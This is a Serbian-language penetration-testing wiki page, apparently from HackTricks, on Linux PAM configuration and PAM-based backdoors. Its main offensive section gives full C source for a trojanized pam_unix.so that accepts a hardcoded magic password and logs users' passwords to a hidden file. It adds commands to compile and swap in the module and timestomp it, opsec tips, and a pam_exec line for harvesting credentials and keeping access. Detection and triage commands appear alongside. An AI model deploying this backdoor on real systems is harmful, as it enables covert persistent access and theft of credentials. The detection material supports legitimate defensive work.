# <span class="translation-source-anchor" id="pam---pluggable-authentication-modules"></span>PAM — прикључиви модули за аутентификацију

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="basic-information"></span>Osnovne informacije

**PAM (прикључиви модули за аутентификацију)** делује као безбедносни механизам који **проверава идентитет корисника који покушавају да приступе рачунарским услугама**, контролишући њихов приступ на основу различитих критеријума. Сличан је дигиталном чувару на капији који омогућава приступ одређеним услугама само овлашћеним корисницима, а истовремено може да ограничи њихово коришћење како би спречио преоптерећење система.

#### <span class="translation-source-anchor" id="configuration-files"></span>Конфигурационе датотеке

- **Solaris** подржава застарелу централну датотеку `/etc/pam.conf`, али актуелне препоруке дају предност датотекама за појединачне услуге у директоријуму `/etc/pam.d`.<sup>[[10]](#references)</sup>
- **Linux системи** дају предност приступу заснованом на директоријуму, у коме се конфигурације за појединачне услуге чувају у директоријуму `/etc/pam.d`. На пример, конфигурациона датотека за услугу пријављивања налази се на путањи `/etc/pam.d/login`.<sup>[[1]](#references)</sup>

Пример PAM конфигурације за услугу пријављивања могао би да изгледа овако:

```
auth required /lib/security/pam_securetty.so
auth required /lib/security/pam_nologin.so
auth sufficient /lib/security/pam_ldap.so
auth required /lib/security/pam_unix_auth.so try_first_pass
account sufficient /lib/security/pam_ldap.so
account required /lib/security/pam_unix_acct.so
password required /lib/security/pam_cracklib.so
password required /lib/security/pam_ldap.so
password required /lib/security/pam_pwdb.so use_first_pass
session required /lib/security/pam_unix_session.so
```

#### <span class="translation-source-anchor" id="pam-management-realms"></span>**PAM управљачке области**

Ове области, односно управљачке групе, обухватају **auth**, **account**, **password** и **session**, а свака је одговорна за различите аспекте процеса аутентификације и управљања сесијом:<sup>[[1]](#references)</sup>

- **Аутентификација**: Проверава идентитет корисника, често тражећи да унесе лозинку.
- **Налог**: Проверава кориснички налог, укључујући услове као што су чланство у групи или ограничења везана за доба дана.
- **Лозинка**: Управља променом лозинки, укључујући проверу сложености и спречавање напада речником.
- **Сесија**: Управља радњама на почетку или крају сесије услуге, као што су прикачињање директоријума или постављање ограничења ресурса.

#### <span class="translation-source-anchor" id="pam-module-controls"></span>**Контроле PAM модула**

Контроле одређују како модул реагује на успех или неуспех и утичу на целокупан процес аутентификације. Оне обухватају:<sup>[[1]](#references)</sup>

- **Обавезни**: Неуспех обавезног модула доводи до коначног неуспеха, али тек након провере свих наредних модула.
- **Неопходни**: Неуспех одмах прекида процес.
- **Довољни**: Ако ниједан претходни модул `required` није отказао, успех одмах враћа резултат и прескаче преостале модуле у истој управљачкој групи.
- **Опциони**: Доводи до неуспеха само ако је једини модул у низу.

#### <span class="translation-source-anchor" id="offensive-semantics-that-matter"></span>Важне семантике за офанзивну анализу

При анализи или измени PAM-а, **место уметања правила** одређује који га низ примењује:<sup>[[1]](#references)[[13]](#references)</sup>

- Директиве `include` и `substack` преузимају правила из других датотека, па измена датотеке `sshd` може утицати само на SSH, док измена датотеке `system-auth`, `common-auth` или другог заједничког низа истовремено утиче на више услуга.<sup>[[1]](#references)[[13]](#references)</sup>
- PAM подржава и контроле у угластим заградама, као што је `[success=1 default=ignore]`. Оне се могу злоупотребити за **прескакање једног или више модула** након успешне прилагођене провере, уместо очигледне замене модула `pam_unix.so`.<sup>[[1]](#references)</sup>
- `module-path` може бити **апсолутна** (`/usr/lib/security/pam_custom.so`) или **релативна** у односу на подразумевани директоријум PAM модула. На савременим Linux системима стварни директоријуми су често `/lib/security`, `/lib64/security`, `/usr/lib/security` или вишеплатформске путање попут `/usr/lib/x86_64-linux-gnu/security`.<sup>[[1]](#references)[[14]](#references)</sup>

Кратак савет за оператере: пре измена увек мапирајте **целокупан граф сервиса** . На пример, `sshd -> password-auth -> system-auth` на неким дистрибуцијама или `sshd -> system-remote-login -> system-login -> system-auth` на другим значи да исти имплант од једне линије може имати много шири домет него што је намеравано.<sup>[[1]](#references)[[13]](#references)</sup>

Прилагођени модул `auth` може да дода интерактивни изазов за `sudo` након лозинке налога. Пре ручног прегледа изазова проверите стварни стек `/etc/pam.d/sudo`, укључену политику, аргументе модула и дозволе над свим наведеним локалним датотекама са подацима. Само доступна листа речи за изазов не заобилази проверу лозинке нити додељује овлашћења у sudoers-у. За привилеговани прелазак и даље су неопходни исправна аутентификација налога, успешно обављање сваког обавезног корака PAM-а и sudo правило које омогућава приступ као root; ненадгледано набрајање не би требало да покрене изазов.

За стари пропуст у власништву у Ubuntu-у [`pam_motd` (CVE-2010-0832)](https://ubuntu.com/security/cve-2010-0832) прегледајте стварну верзију пакета `libpam-modules` и утврдите да ли неки сервис за пријављивање позива погођени модул сесије. Ubuntu је исправио пропуст у верзији **1.1.0-2ubuntu1.1** за 9.10 и **1.1.1-2ubuntu5** за 10.04 LTS; за друга издања или исправке које су добављачи накнадно пренели потребна је засебна процена пакета. Описани сценарио захтевао је да корисник замени свој `.cache` у матичном директоријуму симболичком везом, а затим покрене PAM пријављивање, услед чега је стари модул променио власништво над заштићеним циљним ресурсом. Сам унос `.cache`, линија `pam_motd.so` или стара верзија језгра не доказују изложеност; проверите контролу над матичним директоријумом, стварну верзију модула, доступност пријављивања, руковање симболичким везама, и дозволе над циљним ресурсом, без замене датотека или покретања пријављивања током пасивног набрајања. Погледајте [Ubuntu-ово безбедносно обавештење](https://ubuntu.com/security/notices/USN-959-1).

#### <span class="translation-source-anchor" id="example-scenario"></span>Пример сценарија

У конфигурацији са више auth модула процес се одвија строго утврђеним редоследом. Ако модул `pam_securetty` утврди да терминал за пријављивање није овлашћен, пријављивање као root се блокира, али се ипак обрађују сви модули због статуса „required“. Модул `pam_env` поставља променљиве окружења, што потенцијално побољшава корисничко искуство. Модули `pam_ldap` и `pam_unix` заједно обављају аутентификацију корисника, при чему `pam_unix` покушава да употреби претходно достављену лозинку, чиме се побољшавају ефикасност и флексибилност метода аутентификације.<sup>[[1]](#references)[[13]](#references)[[15]](#references)[[16]](#references)[[17]](#references)</sup>


## <span class="translation-source-anchor" id="pam_permit-in-a-service-stack"></span>`pam_permit` у стеку сервиса

`pam_permit.so` враћа успех за PAM провере. Ако корисник са мањим привилегијама може да мења стварну PAM политику сервиса, уметање овог модула са контролном заставицом која прекида стек аутентификације може да уклони проверу лозинке за тај сервис. За `sudo` прегледајте `/etc/pam.d/sudo` и све укључене датотеке `common-auth` или `system-auth` пре него што одлучите који су сервиси погођени. Заобилажење PAM аутентификације **не** додељује ново sudoers правило; корисник и даље мора имати овлашћење за покретање тражене команде. Proverite redosled pravila i sve prethodne neuspehe za `required`, umesto da pretpostavite da je jedna linija `sufficient pam_permit.so` uvek dovoljna za uspeh.

## <span class="translation-source-anchor" id="backdooring-pam--hooking-pam_unixso"></span>Zadnja vrata u PAM-u – kačenje na `pam_unix.so`

Klasičan trik za održavanje pristupa u visokovrednim Linux okruženjima jeste **zamena legitimne PAM biblioteke trojanizovanom zamenskom bibliotekom**. Na hostu čiji PAM stek učitava `pam_unix.so`, SSH ili prijavljivanje preko konzole mogu da pozovu njenu ulaznu tačku `pam_sm_authenticate()`; zlonamerna zamena može da prikupi akreditive ili da omogući zaobilaženje pomoću *magične* lozinke.<sup>[[2]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="compilation-cheatsheet"></span>Podsetnik za kompajliranje
Primer ispod koristi servisnu ulaznu tačku Linux-PAM-a `pam_sm_authenticate()` i `pam_get_authtok()` za pristup tokenu za autentifikaciju.<sup>[[11]](#references)[[12]](#references)</sup>
<details>
<summary>Primer trojanizovanog `pam_unix.so`</summary>

```c
#define _GNU_SOURCE
#include <security/pam_modules.h>
#include <security/pam_ext.h>
#include <dlfcn.h>
#include <stdio.h>
#include <fcntl.h>
#include <string.h>
#include <unistd.h>

static void *real_module;
static int (*orig_auth)(pam_handle_t *, int, int, const char **);
static int (*orig_setcred)(pam_handle_t *, int, int, const char **);
static const char *MAGIC = "Sup3rS3cret!";

static int load_original(void) {
    if (real_module) return 0;
    real_module = dlopen("/lib/security/pam_unix.so.bak", RTLD_NOW | RTLD_LOCAL);
    if (!real_module) return -1;
    orig_auth = dlsym(real_module, "pam_sm_authenticate");
    orig_setcred = dlsym(real_module, "pam_sm_setcred");
    return (orig_auth && orig_setcred) ? 0 : -1;
}

PAM_EXTERN int pam_sm_authenticate(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    const char *user = NULL, *pass = NULL;
    pam_get_user(pamh, &user, NULL);
    pam_get_authtok(pamh, PAM_AUTHTOK, &pass, NULL);

    /* Magic pwd → immediate success */
    if(pass && strcmp(pass, MAGIC) == 0) return PAM_SUCCESS;

    /* Credential harvesting */
    if (user && pass) {
        int fd = open("/usr/bin/.dbus.log", O_WRONLY|O_APPEND|O_CREAT, 0600);
        if (fd >= 0) {
            dprintf(fd, "%s:%s\n", user, pass);
            close(fd);
        }
    }

    /* Forward to the renamed original module. */
    if (load_original() != 0) return PAM_SYSTEM_ERR;
    return orig_auth(pamh, flags, argc, argv);
}

PAM_EXTERN int pam_sm_setcred(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    if (load_original() != 0) return PAM_SYSTEM_ERR;
    return orig_setcred(pamh, flags, argc, argv);
}
```

</details>

Kompajlirajte i neprimetno zamenite (obrazac zamene i promene vremenskih oznaka dokumentovao je Unit 42). Prilagodite i rezervnu putanju ugrađenu u omotač i naredbe ispod stvarnom direktorijumu PAM modula na ciljnom sistemu:<sup>[[2]](#references)</sup>
```bash
gcc -fPIC -shared -o pam_unix.so trojan_pam.c -ldl -lpam
mv /lib/security/pam_unix.so /lib/security/pam_unix.so.bak
mv pam_unix.so /lib/security/pam_unix.so
chmod 644 /lib/security/pam_unix.so     # keep original perms
touch -r /bin/ls /lib/security/pam_unix.so  # timestomp
```

### <span class="translation-source-anchor" id="opsec-tips"></span>Saveti za operativnu bezbednost
1. **Atomsko prepisivanje** – upišite celu biblioteku u privremenu datoteku, pa je preimenujte na željenu putanju kako ne biste ostavili delimično upisan modul za autentifikaciju.
2. Putanja poput `/usr/bin/.dbus.log` zabeležena je u analizi AuthDoor koju je sproveo Unit 42, pa je korisna i kao indikator za lov na pretnje.<sup>[[2]](#references)</sup>
3. Sačuvajte ulazne tačke koje očekuje PAM stek (na primer, `pam_sm_authenticate` i `pam_sm_setcred`) kako bi ostale operacije upravljanja nastavile da rade.<sup>[[11]](#references)[[18]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Otkrivanje
Za proveru integriteta paketa, RPM proverava metapodatke instaliranih datoteka, `debsums -s` prijavljuje greške kontrolnih suma, a `dpkg -S` u bloku za trijažu proverava vlasništvo nad paketima; sintaksa nadzornog pravila audit-a beleži upise i promene atributa putanje.<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)</sup>
* Uporedite MD5/SHA256 vrednosti za `pam_unix.so` sa onima u paketu distribucije.
* Koristite `rpm -V pam` ili `debsums -s libpam-modules` da biste uočili zamenjene biblioteke bez ručnog izračunavanja kontrolnih suma.
* Proverite da li postoje dozvole za upis za sve korisnike ili neuobičajeno vlasništvo unutar `/lib/security/`.
* Pravilo za `auditd`: `-w /lib/security/pam_unix.so -p wa -k pam-backdoor`.
* Pretražite PAM konfiguracije da biste pronašli neočekivane module: `grep -R "pam_[a-z].*\.so" /etc/pam.d/ | grep -v pam_unix`.

Ta pretraga po `pam_` propušta prilagođene module sa drugim osnovnim imenima od `.so`. Pregledajte **aktivne** linije `auth`, `account`, `password` i `session` u `/etc/pam.d` (i `/etc/pam.conf` gde se koristi), uključujući njihove kontrolne zastavice i sve uključene stekove. Nepoznat modul postavljen kao `auth sufficient` pre uobičajene provere lozinke zahteva proveru vlasništva nad paketom i pregled binarne datoteke; [sintaksa kontrolnih zastavica u PAM-u](https://man7.org/linux/man-pages/man5/pam.d.5.html) može omogućiti da uspeh rano završi taj deo steka. Samo ime modula, neuobičajena vremenska oznaka ili opcija `nodelay` ne dokazuju da je zaobilaženje omogućeno. Ако понашање указује на цурење информација о времену извршавања, прво проверите имплементацију и доступност услуге; рутинско набрајање не би требало непрестано да шаље нагађања за аутентификацију.

### <span class="translation-source-anchor" id="quick-triage-commands-post-compromise-or-threat-hunting"></span>Команде за брзу тријажу (након компромитације или при тражењу претњи)
```bash
# 1) Spot alien PAM objects
find /{lib,usr/lib,usr/local/lib}{,64}/security -type f -printf '%p %s %M %u:%g %TY-%Tm-%Td\n' | grep -E 'pam_|libselinux'

# 2) Verify package integrity
command -v rpm >/dev/null && rpm -V pam || debsums -s libpam-modules

# 3) Identify non-packaged PAM modules
for f in /{lib,usr/lib,usr/local/lib}{,64}/security/*.so; do
    dpkg -S "$f" >/dev/null 2>&1 || echo "UNPACKAGED: $f";
done

# 4) Look for stealth config edits
grep -R "pam_.*\.so" /etc/pam.d/ | grep -E 'plg|selinux|custom|exec'
```

### <span class="translation-source-anchor" id="abusing-pam_exec-for-persistence"></span>Злоупотреба `pam_exec` за опстанак
Уместо замене `pam_unix.so`, мање упадљив приступ је да се у `/etc/pam.d/sshd` дода линија `pam_exec`, тако да позив који стигне до те PAM линије покрене помоћни програм, а уобичајени стек остане нетакнут.<sup>[[4]](#references)</sup>
```bash
# Run during the auth phase; expose_authtok sends the token on stdin
auth optional pam_exec.so quiet expose_authtok /usr/local/bin/.ssh_hook.sh
```
`pam_exec` прима PAM метаподатке у променљивама окружења као што су `PAM_USER`, `PAM_RHOST`, `PAM_SERVICE`, `PAM_TTY` и `PAM_TYPE`. Уз `expose_authtok`, помоћни програм може да прочита до `PAM_MAX_RESP_SIZE` бајтова лозинке са `stdin` током фаза `auth` или `password`. Ако желите да се помоћни програм покреће са ефективним UID-ом уместо стварног UID-а, додајте `seteuid`.<sup>[[4]](#references)</sup>

Практичне напомене прате типове модула и филтер `type=` документован за `pam_exec`:<sup>[[4]](#references)</sup>

- `session optional pam_exec.so ...` је бољи избор за **радње након пријављивања** , као што су поновно отварање сокета или покретање одвојеног демона.
- `auth optional pam_exec.so quiet expose_authtok ...` је уобичајен избор за **прикупљање акредитива** , јер се покреће пре отварања сесије.
- `type=session` или `type=auth` могу да се користе за ограничавање извршавања на одређену PAM фазу и избегавање непотребног двоструког покретања.

При провери привилегија, апсолутна путања до помоћног програма `pam_exec.so` у коју тренутни корисник може да уписује представља кандидата чак и када је датотека означена као датотека којој се може само додавати (`a`): [атрибут дозвољава додавање](https://man7.org/linux/man-pages/man1/chattr.1.html), што може бити довољно да се промени касније понашање скрипте љуске. Прво потврдите да PAM услуга и догађај заиста стижу до те линије, да су помоћни програм и његова надређена путања поуздани и да се команда извршава под идентитетом са већим привилегијама; [`seteuid` мења који се PAM UID користи](https://man7.org/linux/man-pages/man8/pam_exec.8.html). Само датотека у коју може да се уписује или резултат `lsattr` не доказују извршавање са привилегијама.

### <span class="translation-source-anchor" id="surviving-distro-tooling-authselect"></span>Опстанак кроз алате дистрибуције: `authselect`

На системима из породице RHEL и Fedora који користе `authselect`, директне измене генерисаних датотека као што су `/etc/pam.d/system-auth` или `/etc/pam.d/password-auth` могу бити **преписане помоћу `authselect`**. За опстанак, оператери често мењају активни прилагођени профил у директоријуму `/etc/authselect/custom/<profile>/`, а затим га поново бирају.<sup>[[5]](#references)[[19]](#references)</sup>

Уобичајени поступак када имате root приступ:<sup>[[5]](#references)</sup>

```bash
# Inspect the active profile first
authselect current

# If a custom profile already exists, edit its PAM templates instead of system-auth directly
find /etc/authselect/custom -maxdepth 2 -type f \( -name 'system-auth' -o -name 'password-auth' \) -ls

# Regenerate the PAM files after modifying the active custom profile
authselect apply-changes
```

Ово је важно и за офанзивне активности и за тријажу: ако `/etc/pam.d/system-auth` садржи натпис `Generated by authselect` и `Do not modify this file manually`, стварна тачка опстанка можда се налази у `/etc/authselect/custom/`, а не у `/etc/pam.d/`.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="recent-tradecraft-seen-in-the-wild"></span>Недавне тактике уочене у пракси

Недавни извештаји из 2025. о Линукс бекдору **Plague** показали су исту основну идеју у напреднијем облику: злонамерну PAM компоненту са **статичком лозинком за заобилажење**, уз уклањање променљивих окружења повезаних са SSH-ом и историје љуске (`HISTFILE=/dev/null`) како би се смањили трагови сесије након пријављивања.<sup>[[3]](#references)</sup> То је користан образац за тражење претњи, јер логика бекдора може да се налази у PAM-у, док се трагови прикривања појављују тек **након** успешне аутентификације.


## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [pam.conf(5) / pam.d(5) - приручник Linux-PAM-а](https://man7.org/linux/man-pages/man5/pam.d.5.html)
- [2] [Приручник прикривеног оператера: инфилтрација у глобалне телекомуникационе мреже - Unit 42](https://unit42.paloaltonetworks.com/infiltration-of-global-telecom-networks/)
- [3] [Nextron Systems - Plague: новооткривена позадинска врата за Linux заснована на PAM-у](https://www.nextron-systems.com/2025/08/01/plague-a-newly-discovered-pam-based-backdoor-for-linux/)
- [4] [pam_exec(8) - приручник Linux-PAM-а](https://man7.org/linux/man-pages/man8/pam_exec.8.html)
- [5] [Подешавање аутентификације корисника помоћу authselect-а - Red Hat Enterprise Linux](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/10/html/configuring_authentication_and_authorization_in_rhel/configuring-user-authentication-using-authselect)
- [6] [rpm(8) - RPM](https://rpm.org/docs/4.20.x/man/rpm.8)
- [7] [debsums(1) - Debian странице приручника](https://manpages.debian.org/unstable/debsums/debsums.1.en.html)
- [8] [auditctl(8) - страница приручника за Linux](https://man7.org/linux/man-pages/man8/auditctl.8.html)
- [9] [dpkg-query(1) - Debian странице приручника](https://manpages.debian.org/testing/dpkg/dpkg-query.1.en.html)
- [10] [Управљање аутентификацијом у систему Oracle Solaris 11.4](https://docs.oracle.com/cd/E37838_01/pdf/E67470.pdf)
- [11] [pam_sm_authenticate(3) - приручник Linux-PAM-а](https://man7.org/linux/man-pages/man3/pam_sm_authenticate.3.html)
- [12] [pam_get_authtok(3) - приручник Linux-PAM-а](https://man7.org/linux/man-pages/man3/pam_get_authtok.3.html)
- [13] [Водич за аутентификацију на нивоу система - Red Hat Enterprise Linux 7](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html-single/system-level_authentication_guide/index)
- [14] [Списак датотека Ubuntu пакета: libpam-modules/noble/amd64](https://packages.ubuntu.com/noble/amd64/libpam-modules/filelist)
- [15] [pam_env(8) - приручник Linux-PAM-а](https://man7.org/linux/man-pages/man8/pam_env.8.html)
- [16] [pam_unix(8) - приручник Linux-PAM-а](https://man7.org/linux/man-pages/man8/pam_unix.8.html)
- [17] [pam_ldap(5) - Debian странице приручника](https://manpages.debian.org/testing/libpam-ldap/pam_ldap.5.en.html)
- [18] [pam_sm_setcred(3) - приручник Linux-PAM-а](https://man7.org/linux/man-pages/man3/pam_sm_setcred.3.html)
- [19] [Измене/Учинити Authselect обавезним - вики пројекта Fedora](https://fedoraproject.org/wiki/Changes/Make_Authselect_Mandatory)

{{#include ../../banners/hacktricks-training.md}}
